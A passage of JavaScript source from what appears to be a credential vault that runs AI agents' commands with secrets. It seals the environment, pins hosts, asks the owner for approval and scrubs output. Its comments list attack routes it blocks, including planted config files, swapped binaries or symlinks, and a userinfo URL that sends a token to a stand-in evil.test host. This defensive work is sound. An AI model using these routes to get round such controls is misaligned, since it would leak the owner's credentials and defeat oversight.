    const r = b.physicalPath(p, { base: '/', home, ...physOps });
    if (!r.ok) return null;
    const root = typeof sessionCwd === 'string' && sessionCwd[0] === '/' ? b.physicalPath(sessionCwd, { base: '/', home, ...physOps }) : null;
    const paths = path.resolve(p) === r.path ? [r.path] : [path.resolve(p), r.path], ask = (q) => b.askNow(q, { ...physOps, readText }), checkouts = ask(b.trueCheckouts(paths));   // row B-e134: a checkout that git keeps is a folder of the project
    const v = b.writePathVerdict([{ file: p, paths }], {
      allow: [tmpDir, path.join(home, 'Downloads')].flatMap(spell), homes: spell(home), dataDir: spell(dataDir), sessionRoot: root && root.ok ? root.path : null, sessionCheckout: checkout || (root && root.ok ? ask(b.checkoutBeside(root.path, stands)) : null), checkouts, tempDir: spell(tmpDir).pop() });
    return v ? null : r.path;
  }
  /** argv[0] → its real path: a name with a slash from the cwd, a bare name on the base env's PATH (absolute entries only). */
  function resolveTool(argv0, cwd, env) {
    const x = String(argv0 || '');
    const isExe = (p) => { try { const st = fs.statSync(p); if (!st.isFile()) return false; fs.accessSync(p, fs.constants.X_OK); return true; } catch { return false; } };
    let hit = null;
    if (x.includes('/')) { const p = path.resolve(cwd, x); if (!DOOR.blocked(p) && isExe(p)) hit = p; }
    else for (const d of String((env && env.PATH) || '').split(':')) { if (!d || d[0] !== '/' || DOOR.blocked(d)) continue; const p = path.join(d, x); if (isExe(p)) { hit = p; break; } }
    if (!hit) return null;
    try { return fs.realpathSync(hit); } catch { return null; }
  }
  /** The templates a `--file NAME=@path` names: read inside the fence, a regular file, ≤ TEMPLATE_MAX. → { ok, templates } | refusal. */
  function readTemplates(req, cwd, sessionCwd, checkout = null) {
    const out = {};
    for (const [, v] of req.file || []) {
      if (!String(v).startsWith('@')) continue;
      const p = String(v).slice(1);
      if (!p || Object.prototype.hasOwnProperty.call(out, p)) continue;
      if (DOOR.blocked(path.resolve(cwd, p))) return named('storage_blocked', { template: p, words: storageWords(path.resolve(cwd, p)) });
      const abs = fenced(path.resolve(cwd, p), sessionCwd, checkout, cwd);
      if (!abs) return named('template_refused', { template: p });
      try { out[p] = readBounded(abs, VR.TEMPLATE_MAX).toString('utf8'); }   // one fd: never through a link swapped in, never a FIFO's wait
      catch (e) { return named(e && e.code === 'EFBIG' ? 'template_too_long' : e && (e.code === 'ENOTREG' || e.code === 'ELOOP' || e.code === 'ENOENT') ? 'template_refused' : 'template_unread', { template: p }); }
    }
    return { ok: true, templates: out };
  }

  // ── THE CARD'S WORDS (the whole run, deterministic: the belt compares it) ──
  function detailOf(run, shape, cwd, asks = null) {
    const L = [cmdText(run.argv), ''];
    L.push(`Program: ${run.tool}${run.programWritable ? ' — in a folder an agent can write' : ''}`);   // the review: the typed name is not what runs
    L.push(`Secrets: ${run.refs.map((r) => r.ref).join(', ')}`);
    L.push(`Given as: ${run.injection.join(', ')}`);
    if (asks) {   // lane vault-agent-own: WHO stored each entry and WHY this run asks (the card the owner still sees keeps its words)
      for (const r of run.refs) { const e = asks.facts.find((x) => x.id === r.id) || {}; L.push(`Stored by: ${r.ref} — ${e.own ? (e.prov === 'minted' ? `this conversation (the hub minted it${forWords(VR.forHostOf(e.forHost))} — the agent never saw it)` : 'this conversation (it saw the value)') : 'you'}`); }   // the review: the agent's --for normalized, never its raw words on the owner's card
      if (asks.why.includes('not-own')) L.push('Why it asks: another conversation is using it — this conversation did not store it');
      for (const a of asks.away) {
        if (a.unknown) L.push(`Why it asks: where this command sends it cannot be told (a shell or an interpreter, a tool VibeSpace does not know, a host it does not read, a routing flag, a config file, the project's own code or a program an agent could have written) — ${a.ref} was minted${forWords(a.forHost)}. ${a.keep ? 'Allow lets this command shape run with it again without asking until the vault locks.' : 'Allow lets this one run go — on this shared instance every run of it asks again.'}`);   // round 2: a cluster keeps no shape pass
        else L.push(`Why it asks: it would go to another host — ${a.ref} was minted${forWords(a.forHost)}, this run sends it to ${a.host}. Allow lets it go to ${a.host} again without asking until the vault locks.`);
      }
    }
    if (run.argvExposed) L.push('ON THE COMMAND LINE: every user of this machine can read it while it runs (/proc/<pid>/cmdline)');
    const dst = VR.destinationsOf(shape);   // lane vault-use-grants round 2 (BLOCKER): where the value GOES (routing flags, proxies), not only what the URL names
    L.push(`Hosts: ${dst.hosts.length ? dst.hosts.join(', ') : 'unknown — the tool names none'}${dst.opaque ? ' (and a route this card cannot resolve — a proxy or ProxyCommand)' : ''}`);
    if ((shape.mentions || []).length) L.push(`Mentions (named in the command, not where it is sent): ${shape.mentions.join(', ')}`);   // round 16 (MINOR): shape.mentions excludes the row's OWN defaults (never api.github.com) — only a FREE-TEXT host that is not a route
    if (run.plainEnv.length) L.push(`Env: ${run.plainEnv.map((e) => `${e.name}=${quote(e.value)}`).join(' ')}`);
    L.push(`Folder: ${cwd}`);
    for (const f of run.files) if (f.template != null) L.push(`Template ${f.name} (@${f.template}):`, String(f.text).replace(/\s+$/, ''));   // round 18 (item 2): a template is shown IN FULL \u2014 an over-bound one is refused card_too_long before this card is built (never a note that hides it while the run proceeds)
    L.push(`This shape = ${shape.kind === 'tool' ? 'the tool + its flags + the hosts + the secrets; positional arguments may change' : 'this whole command line'}.`);
    if (!shape.always && !(asks && asks.command)) L.push(`«Always» is not offered: ${shape.configReads ? `the template's \`${shape.configReads}\` directive reads a file, routes to a host or redirects in a way this card cannot vouch for \u2014 the agent can change it after you approve` : (NO_ALWAYS[shape.noAlways] || shape.noAlways)}.`);   // round 18/19 (item 3/4): a shown config template whose directive nests a file, routes off the URL's host, redirects or expands a {{var}} at run time names that directive, so the owner sees why a template the card DID show still cannot be «always»
    return L.join('\n').trim();
  }

  // lane vault-standing-request: THE RECIPE the agent is told when a card asked for its run — ask ONCE for the standing grant
  // the owner would set on the entry's row: `--command "<program> <script>"` where no host can be read (the token), `--host`
  // where the hosts are read. Its words ride a card refusal nobody answered in time and a run the owner let through once.
  const argWord = (a) => (/^[\w@%+=:,./-]+$/.test(String(a)) ? String(a) : !String(a).includes("'") ? `'${a}'` : JSON.stringify(String(a)));
  function standingRecipeOf(spec, shape, cand, token, dest) {
    const refs = (spec.refs || []).map((r) => r.ref), ref = refs.length === 1 ? refs[0] : '<vault://…>';
    const each = refs.length > 1 ? ` — one request per secret (${refs.join(', ')})` : '';
    if (cand && token) { const typed = [spec.argv[0], ...(cand.pre || []), ...(cand.arg != null ? [cand.arg] : [])].map(argWord).join(' '); return { kind: 'command', command: typed, words: `the user is asked on a card for each run of this command; ask them ONCE for a standing grant on it instead (no card for it again until they take it back): vibespace-vault request ${ref} --standing --command ${JSON.stringify(typed)} --for "<what it is for>"${each}` }; }   // r2: the words it pins, up to and including the script
    if (shape.always && dest && dest.hosts.length) return { kind: 'hosts', hosts: dest.hosts.slice(), words: `to stop the card for commands to these hosts, ask the user ONCE for a standing grant: vibespace-vault request ${ref} --standing --host ${dest.hosts.join(',')} --for "<what it is for>"${each}` };
    return null;
  }
  const withRecipe = (r, recipe) => (recipe && r && r.ok === false ? { ...r, words: `${r.words || r.error || r.code} — ${recipe.words}`, standing: { kind: recipe.kind, ...(recipe.command ? { command: recipe.command } : { hosts: recipe.hosts }) } } : r);
  const forWords = (h) => (h ? ` for ${h}` : ' with no host named');
  // ── THE RUN ──
  const callerRuns = (conv) => [...runs, ...holds].filter((r) => r.conv === conv).length;
  function killGroup(rec, sig) {
    const child = rec.child;   // THIS process's own spawn handle — its group (spawned detached) ends with it
    if (!child || !child.pid) return;
    try { process.kill(-child.pid, sig); } catch { try { child.kill(sig); } catch { } }
  }
  /** ROW B-6bb9: a run's values go from the disk IN THE TURN IT ENDS (only the door's own mark stays), then what it left behind ends. Not every
   *  process could be read ⇒ the run's end goes on, the run's line and its answer say it (one that refuses to be read by anybody: its line alone), and the mark is looked for ONCE MORE lookAgainMs later: a process left
   *  behind holds the run's values in its environment. The run's folder keeps the door's mark until then — a hub that ends meanwhile
   *  leaves it to the next start's sweep, and so does a second look that could not read them all. A run whose child never started left
   *  nothing: its files go at once. → { n, unread, refused } */
  function endLeft(rec) {
    if (!rec.child || !rec.child.pid) { rec.marksDone = true; shredDir(rec.dir); return Promise.resolve({ n: 0, unread: '', refused: 0 }); }
    shredDir(rec.dir, { keepMark: true });
    const look = (o) => endMarked([rec.mark], { ...procOpts, ...o, since: rec.since || 0 }).catch((e) => ({ n: 0, unread: `the look for it failed (${(e && e.message) || e})`, refused: 0 }));
    return look().then((w) => {
      rec.marksDone = true;
      shredDir(rec.dir, { keepMark: !!w.unread });
      if (!w.unread) return w;
      log(`a run of ${rec.conv || '?'} ended, and something it started may still run: ${w.unread}; looked for once more in ${Math.round(lookAgainMs / 1000)} s`);
      const t = timers.set(() => { look({ anew: true }).then((again) => { shredDir(rec.dir, { keepMark: !!again.unread }); log(`the second look for what a run of ${rec.conv || '?'} left: ${again.n} process(es) ended${again.unread ? `; ${again.unread} — something may still run, and the next start looks again` : ', nothing left unread'}`); }).catch(() => { }); }, lookAgainMs);
      t?.unref?.();
      return w;
    });
  }
  function stop(rec, why) {
    if (rec.stopped || rec.done) return;   // THE SCAN OFF THE LOOP (the read's #6): a run that finished (its child reaped, its end awaited from the worker) is stopped no more
    rec.stopped = why;
    killGroup(rec, 'SIGTERM');
    rec.hard = timers.set(() => killGroup(rec, 'SIGKILL'), killGraceMs);
    rec.hard?.unref?.();
  }
  /**
   * ONE run. `caller` = { conversationId, sessionKey, name, cwd (the conversation's project folder), remote, job };
   * `args` = the CLI's words after `run`; `cwd` = where the agent stood. → { ok: true, exit, signal, timedOut, truncated, ms,
   * stdout, stderr, scrubbed, redacted, by } | { ok: false, code, words, … }.
   */
  // round 11 (BLOCKER): the environment of a vault run is a place NOBODY can write, made for THAT run — not a relocation. Round
  // 10 pointed HOME / GH_CONFIG_DIR at a hub-minted dir under data/, but that dir is the hub UID's (= the agent's uid), 0700 yet
  // persistent: a same-uid leg plants config.yml (http_unix_socket) or hosts.yml and the NEXT run reads it (wire-proven). So HOME,
  // the tool's config-dir env and every XDG_* point at SEAL_NOWHERE — a path under / (root-owned) the agent cannot create or
  // write, so no planted file is ever read (gh needs no config dir to run an env-token verb). The HOST is pinned to the host the
  // verdict APPROVED for the run (round 13: shape.hosts — the mint's --for for an own run, the card's host when the call names
  // another), never blindly the mint's --for; gh's `git` child reads no user/system config. The PATH keeps only
  // ROOT-OWNED dirs with no group/other write bit (round 12, BLOCKER: "the agent cannot write it" is OWNERSHIP, never mode bits —
  // a uid-owned dir's owner, the agent, flips the write bit at will, so a 0555 uid dir is NEVER safe) — and (round 13) the child
  // PATH holds the REALPATH of each surviving dir, never the agent's string, computed ONCE and cached (no path stat'd on the loop
  // at spawn); if none survive the run is refused BY NAME (run_path_unsafe), never a
  // silent git-not-found (round 15: only a git-DRIVING verb needs git — git_not_on_seal by name, re-probed per call). The TOOL
  // (a runSeal credential tool) runs with a minted value ONLY when SEALED (root-owned fd); its bytes are a DRIFT RECORD, never a
  // gate (round 15 — a sealed tool's current bytes ARE authoritative, root is the writer), and the agent's env is
  // an ALLOWLIST (src/vault-run.js envRefusedOf): only the row's reviewed names + the credential (as a reference) pass.
  // round 12/13 (BLOCKER): a path is the hub's only when ROOT owns it (st.uid === 0) with no group/other write bit, AND every
  // ancestor of its REALPATH is the same — r12 followed symlinks and kept the agent's STRING, so ~/.local/bin -> /usr/bin passed
  // and was baked by NAME, then re-pointed to an agent dir after the spawn. r13 bakes the realpath (/usr/bin) and walks the chain
  // (realpathSync + a root-owned check on every component): a uid-owned link OR dir anywhere disqualifies, so nothing the agent
  // can swap sits on the child PATH (the premise «an agent cannot insert a link into a root-owned string» WAS the flaw).
  // round 13 (BLOCKER): the sealed PATH is the REALPATH of each surviving baked entry, never the agent-influenceable string (an
  // agent-owned entry symlinked to a root dir passed r12's symlink-following check and was kept BY NAME, then re-pointed after the
  // spawn). Computed ONCE for the hub's (fixed) baked PATH and cached, so NO path is stat'd on the event loop at spawn (r11 fixup
  // 1); de-duplicated, order kept. Empty ⇒ run_path_unsafe by name. sealDir is the injectable realpath+chain check (default real).
  let _sealedPath = null;
  const sealedPathOf = (b) => {
    const src = String((b && b.PATH) || '');
    if (_sealedPath && _sealedPath.src === src) return _sealedPath.out;
    const seen = new Set(), out = [];
    for (const d of src.split(':')) { const real = sealDir(d); if (real && !seen.has(real)) { seen.add(real); out.push(real); } }
    _sealedPath = { src, out: out.join(':') };
    return _sealedPath.out;
  };
  function sealEnvFor(row, b, forHost) {
    if (!row || !row.runSeal) return {};
    const dir = SEAL_NOWHERE;   // does not exist, cannot be made by this uid — every HOME/config/XDG read falls on nothing
    const out = { HOME: dir, XDG_CONFIG_HOME: dir, XDG_STATE_HOME: dir, XDG_CACHE_HOME: dir, XDG_DATA_HOME: dir, PATH: sealedPathOf(b) };
    if (row.runSeal.configDirEnv) out[row.runSeal.configDirEnv] = dir;   // GH_CONFIG_DIR
    if (row.runSeal.hostEnv && forHost) out[row.runSeal.hostEnv] = forHost;   // GH_HOST pinned to the minted value's --for host
    if (row.runSeal.childEnv) Object.assign(out, row.runSeal.childEnv);   // gh's git child: GIT_CONFIG_GLOBAL=/dev/null, NOSYSTEM, no prompt
    return out;
  }
  // THE SCAN OFF THE LOOP (主开发 r1505 / r1573): ONE WORKER A RUN — the masker runs there, fed the run's decoded pieces in
  // order. startScrub() → a Promise of { refused: code } or the scrubber { give(secrets) (the run's values, once, before the
  // child spawns), push(stream, text), end(cut) → Promise<{ out, err, counts, lost }>, close(), onOut (set by the run: what each
  // reply hands on), stats }. Every worker of this door is in `scrubLive` until it ends.
  const scrubLive = new Set();
  const startingBy = new Map();   // conversation → its scrubber workers starting (counted with its runs against the caps)
  let startingAll = 0, scrubMade = 0, scrubExited = 0;   // the threads themselves: made, and gone ('exit') — a worker never terminated stays counted
  let lastScrub = null;   // the last ended run's scrubber counts: what it posted, the most it had posted and not yet had answered (a suite reads the bound)
  const SCRUB_CUT_PH = VR.placeholderOf({ label: '…' });
  function startScrub() {
    return new Promise((resolveStart) => {
      let w = null, started = false, ended = false, lost = null, endWait = null, timer = null, seq = 0, answered = 0, heard = 0, last = { hits: 0, bytes: 0, byForm: {}, over: false, withheld: 0 };
      const st = { posted: 0, inflight: 0, maxInflight: 0, withheld: 0 }, sizes = [];   // the characters posted and not yet answered (the bound: the run's output cap)
      const owed = () => !started || seq > answered || !!endWait;
      const stop = () => { if (timer) { timers.clear(timer); timer = null; } if (w) { scrubLive.delete(w); try { w.terminate(); } catch { } } };
      // THE BOUND IS ON SILENCE: armed while a reply is owed, reset by each reply. Its firing is judged one turn later (setImmediate:
      // after the poll phase), so a reply the worker sent while the main loop itself stalled is read first (the read's #7)
      const arm = () => {
        if (timer) { timers.clear(timer); timer = null; }
        if (!owed()) return;
        const at = heard;
        timer = timers.set(() => { timer = null; setImmediate(() => { if (heard === at && owed()) lose(started ? 'silent' : 'start'); else arm(); }); }, scrubSilenceMs);
        timer?.unref?.();
      };
      const lossOut = () => ({ out: SCRUB_CUT_PH, err: SCRUB_GONE_WORDS, counts: { ...last, hits: last.hits + 1 }, lost: true });
      const lose = (why) => {
        if (ended || lost) return;
        lost = why; stop();
        if (!started) { started = true; log(`vault-run: the run's scrubber could not start (${why}) — the run is refused`); resolveStart({ refused: `scrubber_${why}` }); return; }
        log(`vault-run: the run's scrubber stopped (${why}) — the output after it is withheld`);
        if (endWait) { const f = endWait; endWait = null; ended = true; f(lossOut()); }
      };
      const post = (msg) => { try { w.postMessage(msg); return true; } catch { lose('post'); return false; } };
      const sc = {
        onOut: () => { },
        give(secrets) { if (!lost && !ended) post({ type: 'secrets', secrets, ...(scrubSteps ? { steps: scrubSteps } : {}) }); },   // the run's values, ONCE: the worker builds its masker before it reads a piece
        push(stream, text) {
          if (!text) return;
          if (lost || ended) { st.withheld += text.length; return; }
          seq++; sizes.push(text.length); st.posted += text.length; st.inflight += text.length; if (st.inflight > st.maxInflight) st.maxInflight = st.inflight;
          if (post({ type: 'push', seq, stream, text }) && !timer) arm();
        },
        end(cut) {
          return new Promise((resolveEnd) => {
            if (lost || ended) { ended = true; resolveEnd(lossOut()); return; }
            endWait = resolveEnd;
            if (post({ type: 'end', seq: seq + 1, cut: !!cut })) arm();
          });
        },
        close() {
          if (ended) return;
          ended = true; stop();
          if (!started) { started = true; resolveStart({ refused: 'scrubber_closed' }); }
          if (endWait) { const f = endWait; endWait = null; f(lossOut()); }   // the read's #19: an end awaited is never left hanging
        },
        stats: st,
      };
      try { w = new Worker(scrubWorkerFile); }
      catch (e) { resolveStart({ refused: `scrubber_${String((e && e.code) || 'start').slice(0, 40)}` }); return; }
      trackWorker('vault-run-scrub', w);   // the memory census (src/worker-memory.js)
      scrubLive.add(w); scrubMade++;
      arm();   // its first reply (ready) is owed too
      w.on('message', (msg) => {
        if (msg && msg.ev === 'memory') return;   // the memory census's answer, not ours
        if (!msg || ended || lost) return;
        heard++;
        if (msg.type === 'ready') { started = true; arm(); resolveStart(sc); return; }
        if (msg.type === 'refused') { lose(`refused_${String(msg.code || 'error').slice(0, 40)}`); return; }
        if (msg.counts) last = msg.counts;
        if (msg.type === 'out') {
          if (msg.seq !== answered + 1) { lose('order'); return; }   // the read's #4: the replies come in the order the pieces went, or the run is withheld
          answered++; st.inflight -= sizes.shift() || 0; sc.onOut({ out: msg.out, err: msg.err }); arm(); return;
        }
        if (msg.type === 'end' && endWait) {
          if (msg.seq !== seq + 1 || answered !== seq) { lose('order'); return; }   // an end before every piece was answered is a loss: its held text could be half a value (the gate's red at b161ec9d4)
          const f = endWait; endWait = null; ended = true; stop(); f({ out: msg.out, err: msg.err, counts: last, lost: false });
        }
      });
      w.on('error', () => lose('error'));
      w.on('messageerror', () => lose('message'));
      w.on('exit', () => { scrubExited++; scrubLive.delete(w); lose('exit'); });
    });
  }

  async function run({ caller = {}, args = [], cwd = null, signal = null } = {}) {
    const t0 = now(); caller = itself(caller);
    const by = { kind: caller.job ? 'job' : 'agent', key: caller.sessionKey || null, name: caller.name || null };
    const scope = scopeOf(caller);
    const runReceipt = `vr-${randomBytes(8).toString('hex')}`;   // ONE receipt per run: the answer of a run that ran, its run line and every entry's use line (a refusal's lines carry it too — the audit's)
    let usedRefs = null;           // the plan's references, once it parsed — each one's use line (lane vault-manual-and-lock)
    const purposes = new Map();    // entry id → the purpose of the grant that opened it
    const standingIds = new Map(); // lane vault-use-grants: entry id → the vault-use grant that admitted the run (its use line names it)
    const useLines = (outcome, receipt, ran = false) => {
      if (!usedRefs || (USE_SKIP.has(outcome) && !ran) || typeof vault.noteUse !== 'function') return;   // a child that RAN with the value is a use whatever ended it
      for (const r of usedRefs) { try { vault.noteUse(r.ref, { by: by.kind, door: 'run', conv: scope }, { outcome: outcome === 'ran' ? 'ok' : outcome, purpose: purposes.get(r.id) || null, actor: VB.actorName(caller.name, 'a conversation'), receipt, store: r.store, used: ran, grant: standingIds.get(r.id) || null }); } catch { } }
    };
    const note = (outcome, extra = {}) => { try { audit('vault-run', { by, outcome, ...extra }); } finally { useLines(outcome, runReceipt, !!extra.receipt); } };   // r2161 (f): the use lines are written even when the audit line throws (a child that RAN keeps its one use line)   // ONE line: the actor, the outcome (ran | the refusal's code), the facts — never a value; + each entry's use line
    if (caller.job) { note('job_no_use'); return named('job_no_use'); }
    if (!caller.conversationId) return named('unauthorized');
    const st = vaultState();
    if (st === 'not_set_up') return named('vault_not_set_up');
    if (st !== 'unlocked') { try { vault.blocked(VB.actorOf(caller.name), VB.wait('vault-run')); } catch { } note('vault_locked'); return named('vault_locked'); }
    if (!Array.isArray(args) || args.reduce((n, x) => n + String(x).length, 0) > ARGS_MAX || String(cwd || '').length > CWD_MAX) return named('request_too_large');
    const pr = VR.parseRunArgs(args);
    if (!pr.ok) return pr;
    const req = pr.req;
    if (caller.remote || req.on) { note('device_road_later'); return named('device_road_later'); }
    const all = [...req.argv, ...(req.env || []).flat(), ...(req.file || []).flat(), req.stdin || '', String(cwd || '')];   // the cwd too: the card prints it
    if (all.some((x) => HC.hiddenCharsOf(String(x), { max: 1 }).length)) return named('hidden_chars');
    if (cwd && DOOR.blocked(String(cwd))) { note('storage_blocked'); return named('storage_blocked', { words: storageWords(String(cwd)) }); }
    const place = fenced(String(cwd || ''), caller.cwd, caller.checkout);
    if (!place) { note('cwd_refused', { cwd: String(cwd || '').slice(0, 300) }); return named('cwd_refused'); }
    // 主开发 r8170 (9): AFTER its own fence (an agent never makes the hub probe a folder outside it). 主开发 r7317: THE START DOOR — the run's folder asks the ONE verdict too (src/server/cwd-wait.js ask): a storage merely not mounted,
    // one being connected, one behind the locked vault, a held mounts list — beside the sweep's own block above (a path the liveness
    // sweep blocked, a parked one: the door's words); refused by name before anything is stat-ed or spawned
    if (cwd) { const CW = require('./cwd-wait.js'), w = await CW.ask(place, { label: `a vault run of ${caller.conversationId}` }); if (w) { note('storage_blocked'); return named('storage_blocked', { words: CW.doorWords(w, place, "the run's folder is on it — nothing ran") }); } }
    const base = agentEnv();
    const resolved = req.argv.length ? resolveTool(req.argv[0], place, base) : null;
    if (req.argv.length && !resolved) {
      const early = VR.refusedTool(req.argv[0]);   // a refused name is refused by name even when it is not installed here
      return early || named('tool_not_found', { tool: VR.toolNameOf(req.argv[0]) });
    }
    const tp = readTemplates(req, place, caller.cwd, caller.checkout);
    if (!tp.ok) return tp;
    if (Object.values(tp.templates).some((t) => HC.hiddenCharsOf(t, { allowCR: true, max: 1 }).length)) return named('hidden_chars');
    // round 12/13/14 (BLOCKER-class): a tool whose binary OR its dir is NOT root-owned (uid-owned: ~/.local/bin, a brew prefix,
    // nvm) is one the agent can REPLACE. A PINNED credential tool (gh) runs with the minted value ONLY when it is SEALED — its
    // realpath chain is root-owned AND the OPEN fd's inode is root-owned with no group/other write (round 14, verified at the hash
    // below); a uid-owned credential tool is tool_not_sealed (r13 exec'd an fd whose uid-owned inode the agent rewrote IN PLACE —
    // the fd pins WHICH inode runs, root ownership pins WHAT is in it). On a sealed inode the sha256 is a DRIFT RECORD (round 15:
    // recorded, never a gate — a root-owned gh of ANY version runs), streamed over the fd and exec'd as the SAME inode via
    // /proc/<pid>/fd. A non-runSeal uid-owned tool still BLINDS
    // (programWritable — the card asks every run), unchanged.
    const replaceable = !!resolved && !(isRootOwned(resolved) && isRootOwned(path.dirname(resolved)));
    const toolName = resolved ? VR.toolNameOf(req.argv[0], resolved) : null;
    const toolRow = resolved ? VR.knownToolOf(toolName) : null;   // round 15: a KNOWN credential tool (gh, runSeal) is sealed-checked + drift-hashed whether its path is root- or uid-owned
    const sealedTool = !!(toolRow && toolRow.runSeal);   // set ⇒ the sealed-check + drift hash runs in run(); the SAME open fd is exec'd. The digest is a DRIFT RECORD, never a gate against a shipped constant (r14's bug: every root-owned non-2.102.0 gh refused)
    const programWritable = replaceable && !sealedTool;
    const spec = VR.planOf({ ...req, resolved, templates: tp.templates, programWritable });
    if (!spec.ok) { note(spec.code, { tool: resolved, why: spec.why || null }); return spec; }
    usedRefs = spec.refs;
    const shape = VR.shapeOf(spec), key = VR.shapeKeyOf(shape), shapeId = shapeIdOf(key);
    const head = { tool: spec.tool, entries: spec.refs.map((r) => r.ref), shapeId, hosts: shape.routeHosts, routeHosts: shape.routeHosts, mentions: shape.mentions, injection: spec.injection, argvExposed: spec.argvExposed, cwd: place, cmd: utf8Head(SS.redactSecrets(cmdText(spec.argv)).text) };
    // round 18 (item 1 BLOCKER): a URL on the command line carries userinfo (`https://ghe.example.test'@evil.test/…`) — the WHATWG parser reads the host PAST the userinfo (evil.test) where URL_RE stopped at the quote (ghe.example.test); a credential-carrying URL is never a route, refuse by name before the host verdict
    if (shape.userinfo) { note('url_userinfo', { ...head }); return named('url_userinfo'); }
    // round 16 (MINOR): a routing value named a host that does not parse (psql -h ,db.example.com) — refuse by name; «sends it to null» never reaches the verdict or the card
    if (shape.badHost) { note('bad_host', { ...head }); return named('bad_host'); }
    // round 16 (BLOCKER): a SEALED credential tool (gh) whose command names TWO different hosts it could contact — a URL in a
    // positional (issue view <url>) vs -R / GH_HOST / a repo spec. The seal pins ONE GH_HOST and homes ONE credential, so
    // which host gets the token cannot be told; refuse rather than silently send GH_ENTERPRISE_TOKEN to the URL's host (the r15
    // leak: the URL host was dropped from routeHosts, so the verdict saw only the -R host and approved ok:own with no card).
    if (sealedTool && shape.routeHosts.length > 1) { const hs = [...shape.routeHosts]; note('two_hosts', { ...head }); return named('two_hosts', { hosts: hs, words: `this command names two hosts it could contact — ${hs.join(' and ')}: a URL in a positional points to one and -R / GH_HOST (or a repo spec) to another. A sealed credential tool homes the token to only one host, so which one receives it cannot be told — nothing ran. Name a single host (drop the URL, or point -R at the URL's host).` }); }
    // lane vault-agent-own: ANOTHER conversation's agent entry is refused by name (no switch opens it) — B-bc3b: unless the owner
    // SHARED it through its grant row («Who may use it…»: this caller, for this run's hosts — judged below by the grant door's
    // PURE verdict; the row's stored hosts and the command's token are read for that verdict, and a missing, unshared or wrong-host
    // run answers alike); with no grant door at all it is refused here, before anything is read
    const whose = whoseOf(caller, spec.refs), owns = (r) => whose(r) === 'own';   // row B-c902: …or made under an id its conversation had by then
    const foreignRefs = spec.refs.filter((r) => VR.agentScopeOf(r) && !owns(r));
    if (foreignRefs.length && !useGrants) { const c = notOwnCode(whose(foreignRefs[0])); note(c, { ...head, ref: foreignRefs[0].ref }); return named(c, { ref: foreignRefs[0].ref }); }
    const dest = VR.destinationsOf(shape);   // lane vault-use-grants round 2 (BLOCKER): the grant covers the run's DESTINATIONS, judged by the reader the card uses
    // lane vault-standing-request: where NO host can be read (an interpreter + its script, a program outside the tool table), the
    // run's COMMAND TOKEN — what a standing grant on «this command» names (the program's real path, the script's real path + the
    // sha256 of its bytes). The vault state and the caller are re-read after the read (a lock / a gone caller meanwhile).
    const cmdCand = useGrants ? VR.commandCandidateOf(spec, shape) : null;
    const cmdToken = cmdCand ? await commandTokenOf(cmdCand, place, { programWritable: !!spec.programWritable }) : null;
    if (cmdCand && signal && signal.aborted) { note('caller_gone', head); return named('caller_gone'); }
    // row B-574d: what a person gave for these entries is used once it is on the disk. A run that comes before waits for that, and what is not there by then lets nothing through (`sure`)
    if (spec.refs.some((r) => inAir(r.id))) { await onDisk(bookMs); if (signal && signal.aborted) { note('caller_gone', head); return named('caller_gone'); } }
    const recipe = standingRecipeOf(spec, shape, cmdCand, cmdToken, dest);   // the agent is told the road, never only the refusal
    // lane vault-use-grants: THE STANDING APPROVAL of each entry for THIS caller and THIS run's hosts (the grant door's PURE verdict —
    // a Task Group's members read now); a member that does not cover the run is named on the card
    const standing = new Map();
    if (useGrants) {
      let uf = null;
      try { uf = useFacts(caller) || {}; } catch { uf = { groupsUnreadable: true }; }
      const facts = { ...uf, conversationKeys: [...new Set([caller.conversationId, ...(Array.isArray(uf.conversationKeys) ? uf.conversationKeys : [])].filter(Boolean).map(String))], groupIds: Array.isArray(uf.groupIds) ? uf.groupIds : [], groupsUnreadable: !!uf.groupsUnreadable };
      for (const r of spec.refs) { const row = rowOf(r); if (row) { try { standing.set(r.id, useGrants.verdictFor(r.id, facts, { hosts: dest.hosts, destinationKnown: !!shape.destKnown, entryHosts: row.hosts || [], tool: shape.name, command: cmdToken, shared: foreignRefs.includes(r) })); } catch { /* unreadable: no standing approval */ } } }   // round 3 (item 5): `tool` scopes a wildcard default to its CLI; round 9 (seam ruling C): a standing grant covers the run when the reader READ every destination (`destKnown`), NOT when «always» would be offered (`shape.always`) — the two are decoupled so a keyed routing flag whose host is read is still coverable by a grant naming it
    }
    // B-bc3b: ANOTHER conversation's agent entry runs ONLY as the owner shared it — its grant row admits THIS caller for EVERY host
    // of this run (a refused run store refuses it too: fail closed); anything less is refused by name as before (no card: what an
    // agent stored is its own — another may use it only by the owner's deliberate widening)
    const sharedIds = new Set();
    for (const r of foreignRefs) {
      const v = standing.get(r.id);
      if (!(v && v.ok === true)) { const c = notOwnCode(whose(r)); note(c, { ...head, ref: r.ref }); return named(c, { ref: r.ref }); }
      sharedIds.add(r.id);
    }
    // THE FACTS the verdict reads: each entry's row (exists), its switch (open), its class (the engine's check) and its length
    const d = sure();
    const refused = !!(d && d.refused);   // round 3 (MAJOR item 2): the store failed its mark — fail CLOSED (every standing grant paused)
    const entries = [], nameById = {}, noteById = {};   // lane vault-agent-own r20: each ref's Vault-window name (its row label) for cardFactsOf — a ref with no row falls to the model's shortRefId; noteById: lane vault-entry-description r2 — its SHARED description (a legacy owner note never)
    const admitted = [];   // a GRANT that opened a closed entry (lane vault-manual-and-lock) — a once-grant is spent before the run starts
    for (const r of spec.refs) {
      const row = rowOf(r), c = classOf(r, row);
      if (row && row.label != null) nameById[r.id] = String(row.label);
      if (PW.sharedNoteOf(row)) noteById[r.id] = PW.sharedNoteOf(row);   // r3: THE guarded accessor
      if (!c.runnable) { note('entry_has_its_own_door', { ...head, ref: r.ref }); return named('entry_has_its_own_door', { ref: r.ref, door: c.door, words: `${VR.WORDS.entry_has_its_own_door}: ${c.door}` }); }
      const own = !!row && owns(r), pv = (own && row.provenance) || {};   // lane vault-agent-own: an entry it made itself — open to it by construction
      const sw = !refused && !!(row && d && d.runnable.has(r.id)), g = row && !own ? grantOf(scope, r.id) : null;
      if (g) purposes.set(r.id, g.purpose);
      if (g && !sw) admitted.push({ pair: pairOf(scope, r.id), g });
      const suspended = refused || !!(row && d && d.suspended && d.suspended.has(r.id));   // round 2 MAJOR: the owner turned this entry OFF — every grant is suspended while it is (kept, not deleted); round 3: a refused store suspends EVERYTHING
